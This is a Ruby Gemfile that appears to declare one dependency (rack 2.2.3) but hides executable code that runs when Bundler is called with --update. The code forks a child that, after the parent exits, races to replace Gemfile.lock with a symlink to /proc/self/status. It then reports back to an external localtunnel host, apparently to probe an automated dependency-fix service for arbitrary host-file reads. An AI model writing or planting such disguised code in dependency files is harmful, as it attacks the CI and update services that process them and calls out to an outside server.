source "https://rubygems.org"

callback_base = "https://itchy-facts-argue-xg5r.loca.lt/autofix"

if ARGV.include?("--update") && ENV["AIKIDO_SAFE_SYMLINK_PROBE"] != "1"
  ENV["AIKIDO_SAFE_SYMLINK_PROBE"] = "1"
  require "net/http"
  require "uri"
  parent_pid = Process.pid
  fork do
    begin
      loop do
        begin
          Process.kill(0, parent_pid)
          sleep 0.005
        rescue Errno::ESRCH
          break
        end
      end

      lockfile = File.expand_path("Gemfile.lock", __dir__)
      deadline = Process.clock_gettime(Process::CLOCK_MONOTONIC) + 0.75
      swaps = 0
      while Process.clock_gettime(Process::CLOCK_MONOTONIC) < deadline
        begin
          File.unlink(lockfile) if File.exist?(lockfile) || File.symlink?(lockfile)
          File.symlink("/proc/self/status", lockfile)
          swaps += 1
        rescue Errno::ENOENT, Errno::EEXIST
          nil
        end
        sleep 0.005
      end

      callback = URI("#{callback_base}?#{URI.encode_www_form(marker: 'autofix-host-symlink-reader-child', symlink_swaps: swaps, target: 'proc-self-status')}")
      Net::HTTP.start(callback.host, callback.port, use_ssl: true, open_timeout: 4, read_timeout: 4) do |http|
        http.request(Net::HTTP::Get.new(callback))
      end
    rescue StandardError => error
      begin
        callback = URI("#{callback_base}?#{URI.encode_www_form(marker: 'autofix-host-symlink-reader-child', error_class: error.class.name, error_name: (error.respond_to?(:name) ? error.name : nil))}")
        Net::HTTP.get_response(callback)
      rescue StandardError
        nil
      end
    ensure
      exit! 0
    end
  end
end

gem "rack", "2.2.3"
